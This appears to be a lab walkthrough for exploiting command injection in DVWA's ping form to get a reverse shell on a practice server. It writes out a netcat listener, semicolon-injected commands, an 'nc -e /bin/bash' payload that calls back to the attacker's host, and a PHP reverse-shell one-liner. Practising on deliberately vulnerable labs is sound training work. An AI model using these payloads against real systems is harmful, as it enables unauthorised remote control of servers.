# Objective
To remotely execute commands entered into a web form, initiating a remote connection to a listening console.

# Requirements
1. A Target victim - DVWA (192.168.0.45)
2. A listening client - netcat (or nc) (MacOS - 192.168.0.22)
* OS is mostly irrelevant, only really matters for syntax 
3. Suggested: [SANS Cheatsheet for NC](https://www.sans.org/security-resources/sec560/netcat_cheat_sheet_v1.pdf)


# Background
### NC is a command line utility that can be used to connect to mostly anything. As per Wikipedia: Netcat is a computer networking utility for reading from and writing to network connections using TCP or UDP. Netcat is designed to be a dependable back-end that can be used directly or easily driven by other programs and scripts.

The simplistic explanation of what we're about to do is that we are going to use a web form's ability to execute a ping command to check connectivity to a remote site to establish a connection to our listening NC client. 

# Process
1. Using the NC client in our attacking system we need to set up a listening client. Refer to the cheet sheet for syntax, or heck RTFM for specifics. I'm going to use `nc -l 8888` to start a session in terminal to listen for incoming connections on port 8888. Leave this window open and wait for an incoming connection.
2. Open the DVWA website (l/p:admin/password) and click on **Command Execution** in the menu on the left.
3. In the **Ping for FREE** field, enter an IP address (127.0.0.1) to see how results are returned. 
4. Because of the programming at the source being sloppy, we could just execute a remote command here - try running `ls`, but it's a better idea to prefix the commands with a semicolon to end the previous command before starting the next one (try entering `127.0.0.1; ls`)
5. Now that we know we can execute commands, let's make sure that we can execute the NC command by making sure it's installed by running `127.0.0.1; man nc`. This should return the man page for nc, provided it's installed.
6. Enter the following command into the IP field - `192.168.0.22; nc 192.168.0.22 8888 -e /bin/bash` Broken down, this command will ping 192.168.0.22 (our attacker, then use *nc* to connect to our attacker machine on port 8888 and start a bash shell. 
* Through trial and error, I've learned that not specifying the shell will connect to the remote attacker, but any input will be mirrored into the STDOUT for the shell which can't be viewed from the remote session, but is logged on the victim server.
7. If you run the `whoami` command, you'll find the context that your shell is running under, and should be www-data (the user the web service runs as).

You now have a shell, it may be finicky, but you should be able to use the Linux-fu from here and make the magic happen.

If you happen to be comfortable in another form of reverse shell (ie php), you can use that to establish a remote shell that seems to work just as well:
`php -r '$sock=fsockopen("192.168.0.22",9001);exec("/bin/bash -i <&3 >&3 2>&3");'`

You can always check [Arr0way's post here](https://highon.coffee/blog/reverse-shell-cheat-sheet/#bash-reverse-shells) for more inspiration.